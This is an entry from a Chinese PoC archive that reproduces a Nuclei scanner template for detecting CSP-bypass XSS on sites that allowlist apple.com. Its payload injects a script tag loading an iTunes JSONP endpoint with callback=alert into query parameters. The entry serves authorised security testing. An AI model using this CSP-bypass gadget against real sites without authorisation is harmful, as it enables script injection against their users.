---
title: 'itunes-csp-bypass: Content-Security-Policy Bypass - iTunes'
cve: ''
severity: 中危
type: ''
vendor: ''
product: iTunes
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/itunes-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/X42WajSXmOSx-HH4FRuDafxFROLFOiinMJ8vApHwlRS52-_sQQc09BGIzihpsTsAttf9k1Zi9qAYawBeORdLMfEeyQwtP8X0S2lVzEQ
references:
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://payatu.com/blog/executing-scripts-in-safari-reader-mode-to-csp-bypass/
- https://cspbypass.com
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://github.com/PortSwigger/csp-bypass
---

# itunes-csp-bypass: Content-Security-Policy Bypass - iTunes

> 数据来源：[BiuPoC](https://poc.biu.life/ti/X42WajSXmOSx-HH4FRuDafxFROLFOiinMJ8vApHwlRS52-_sQQc09BGIzihpsTsAttf9k1Zi9qAYawBeORdLMfEeyQwtP8X0S2lVzEQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：iTunes
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: itunes-csp-bypass

info:
  name: Content-Security-Policy Bypass - iTunes
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,itunes,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "apple.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: itunes_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://itunes.apple.com/se/rss/toppodcasts/json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "itunes_csp_xss == true"
# digest: 4b0a00483046022100b34b4e734e36ce7c9be3afab61164350adca48a1a462c19a5e068512d5e04bf5022100c027069891021e9c4755dceed7c7a88d408854ed8a88d52399d7e1173232399b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_itunes-csp-bypass-content-security-policy-bypass-itunes.yaml`](../../pocs/2025/2025_itunes-csp-bypass-content-security-policy-bypass-itunes.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/itunes-csp-bypass.yaml
- https://github.com/renniepak/CSPBypass
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://payatu.com/blog/executing-scripts-in-safari-reader-mode-to-csp-bypass/
- https://cspbypass.com
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://github.com/PortSwigger/csp-bypass
